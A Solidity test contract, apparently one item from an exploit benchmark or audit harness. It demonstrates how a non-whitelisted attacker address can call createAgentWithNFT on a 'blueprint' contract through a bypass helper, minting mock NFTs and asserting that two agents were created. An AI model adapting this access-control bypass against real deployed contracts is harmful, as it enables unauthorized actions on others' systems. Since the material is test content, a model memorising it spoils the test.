// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        uint256 before = blueprint.totalDeploymentRequest();

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(1)),
            "base64Proposal1",
            address(0),
            "https://example.com",
            1
        );

        vm.prank(attacker);
        bool ok1 = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data1);
        if (!ok1) {
            vm.prank(attacker);
            (bool ok1b,) = address(blueprint).call(data1);
            ok1 = ok1b;
        }
        assertTrue(ok1, "first createAgentWithNFT failed");

        bytes memory data2 = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(uint256(2)),
            "base64Proposal2",
            address(0),
            "https://example.com",
            2
        );

        vm.prank(attacker);
        (bool ok2,) = address(blueprint).call(data2);
        assertTrue(ok2, "second createAgentWithNFT failed");

        assertEq(blueprint.totalDeploymentRequest(), before + 2, "agents not created");
    }
}
